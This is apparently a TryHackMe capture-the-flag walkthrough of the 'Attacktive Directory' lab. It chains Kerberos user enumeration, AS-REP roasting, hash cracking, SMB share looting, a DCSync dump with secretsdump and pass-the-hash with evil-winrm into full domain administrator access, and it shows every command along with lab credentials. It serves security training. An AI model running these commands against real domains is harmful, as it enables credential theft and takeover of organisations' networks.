## AttackFlow

Enumeration started with an Nmap scan confirming an Active Directory domain controller, then CrackMapExec revealed the domain name. Kerbrute validated a provided username list against that domain, and AS-REP Roasting against the valid users recovered a crackable hash. Cracking that hash gave svc-admin's password, which was used to enumerate SMB shares and pull a Base64-encoded credentials file from a backup share, revealing the backup account's password. That backup account had DCSync rights, so secretsdump was used to dump all domain hashes directly, including the Administrator's NTLM hash. That hash was used for pass-the-hash via evil-winrm, granting full Administrator access.

---

### Attacktive Directory — TryHackMe Walkthrough

#### 1. Initial Reconnaissance

An Nmap scan was run against the target to identify open ports and services.

```
nmap -Pn -A -p- -T4 10.64.145.19
```

Ports like 88 (Kerberos), 389 (LDAP), and 445 (SMB) confirmed the target is an Active Directory domain controller.

#### 2. Discovering the Domain Name

CrackMapExec's SMB module was used to enumerate the domain name.

```
crackmapexec smb 10.64.145.19
```

<img width="1100" height="32" alt="Pasted image 20261209184534" src="https://github.com/user-attachments/assets/065bfaed-39bc-44b1-8249-c86f21e05ff3" />

This revealed the domain name as **spookysec.local**.

#### 3. Enumerating Users via Kerberos

Kerbrute was used with a provided username list to validate which usernames exist on the domain. It checks which usernames are valid in an Active Directory domain by sending authentication requests to the Domain Controller.

```
kerbrute userenum -d spookysec.local --dc 10.64.145.19 users.txt
```

```
james@spookysec.local  
svc-admin@spookysec.local  
James@spookysec.local  
robin@spookysec.local  
darkstar@spookysec.local  
administrator@spookysec.local  
backup@spookysec.local  
paradox@spookysec.local  
JAMES@spookysec.local  
Robin@spookysec.local  
Administrator@spookysec.local  
Darkstar@spookysec.local  
Paradox@spookysec.local  
DARKSTAR@spookysec.local  
ori@spookysec.local  
ROBIN@spookysec.local
```


This returned a list of valid usernames, including james, svc-admin, robin, darkstar, administrator, backup, paradox, and a few case variants.

#### 4. AS-REP Roasting

With valid usernames in hand, AS-REP Roasting was attempted to target accounts with `"Do not require Kerberos preauthentication" enabled,` which lets an attacker request an encrypted `Ticket Granting Ticket` without needing a password, then crack it offline.

```
python3.9 /opt/impacket/examples/GetNPUsers.py spookysec.local/ -dc-ip 10.64.145.19 -usersfile users.txt -no-pass -format hashcat
```

<img width="1100" height="288" alt="Pasted image 20261209184648" src="https://github.com/user-attachments/assets/27dc39fa-322c-4092-9ace-56c1719b990e" />

This recovered an AS-REP roastable hash for **[svc-admin@spookysec.local](mailto:svc-admin@spookysec.local)**.

#### 5. Cracking the AS-REP Hash

The hash was cracked offline using Hashcat with a provided password list.

```
hashcat -m 18200 Hash.txt passwords.txt
```

<img width="1100" height="489" alt="Pasted image 20261209184828" src="https://github.com/user-attachments/assets/2fc0f1b8-42bf-4268-936d-14832347de6e" />

Result: **svc-admin : management2005**

#### 6. Enumerating SMB Shares

The cracked credentials were used to enumerate and access SMB shares.

```
netexec smb 10.64.145.19 -u 'svc-admin' -p 'management2005' --shares
```

<img width="1100" height="176" alt="Pasted image 20261209184908" src="https://github.com/user-attachments/assets/faeed783-9c98-4de6-b795-4e42b2661123" />

A share named **backup** stood out and was connected to.

```
smbclient //10.64.145.19/backup -U 'svc-admin'
```

<img width="1100" height="211" alt="Pasted image 20261209184931" src="https://github.com/user-attachments/assets/e45f2c58-2c05-4148-aec2-8bf3582c82dc" />

#### 7. Recovering Backup Credentials

A file named `backup_credentials.txt` was found and downloaded, containing a Base64-encoded string.

```
get backup_credentials.txt
```

`YmFja3VwQHNwb29reXNlYy5sb2NhbDpiYWNrdXAyNTE3ODYw`

Decoding it (e.g. via CyberChef's "From Base64") revealed plaintext credentials.

<img width="1100" height="532" alt="Pasted image 20261209185111" src="https://github.com/user-attachments/assets/7026361e-bcf2-4a49-a044-8db9b8f5ef18" />

Result: **backup : backup2517860**

No other useful files were found in the remaining accessible shares.

#### 8. Dumping NTDS.dit Hashes

The backup account turned out to be a dedicated Domain Controller `backup user` with "`Replicating Directory Changes All"` privilege — meaning `it can sync all AD changes, including password hashes.

<img width="1024" height="727" alt="Pasted image 20261209185120" src="https://github.com/user-attachments/assets/7f5602ec-99bc-4d4d-b412-ca7fbf9b5bcc" />

Knowing this, secretsdump was used to pull every password hash this account has access to directly from the domain controller. We request syncing just by logging to backup account?

```
secretsdump.py spookysec.local/backup:backup2517860@10.64.145.19
```

<img width="1100" height="707" alt="Pasted image 20261209185249" src="https://github.com/user-attachments/assets/1dd673e9-1df7-4fcf-b2a8-7afd788c858a" />

This revealed the Administrator's NTLM hash: **Administrator:500:aad3b435b51404eeaad3b435b51404ee:0e0363213e37b94221497260b0bcb4...**

#### 9. Pass-the-Hash to Full Access

The Administrator's NTLM hash was used directly for a pass-the-hash attack via evil-winrm, skipping the need for a plaintext password.

```
evil-winrm -i 10.64.145.19 -u 'Administrator' -H '0e0363213e37b94221497260b0bcb4...'
```

<img width="1100" height="232" alt="Pasted image 20261209185322" src="https://github.com/user-attachments/assets/3bcf8d36-8b39-4621-b1fb-7a59335b0f24" />

This granted full administrative control over the domain, and the flags were retrieved from each user's desktop (Administrator, backup, svc-admin).

>Backup User Flag: Located at C:\Users\backup\Desktop\PrivESC.txt 
>Administrator User Flag: Located at C:\Users\Administrator\Desktop\root.txt 
>SVC-Admin User Flag: Located at C:\Users\svc-admin\Desktop\user.txt.txt

---

#### Conclusion

This room chained together username enumeration, AS-REP Roasting, SMB share looting, and DCSync-style replication abuse (via a backup account's excessive privileges) into full Domain Administrator access — a good contrast to RazorBlack since it demonstrates privilege abuse through replication rights rather than SeBackupPrivilege.
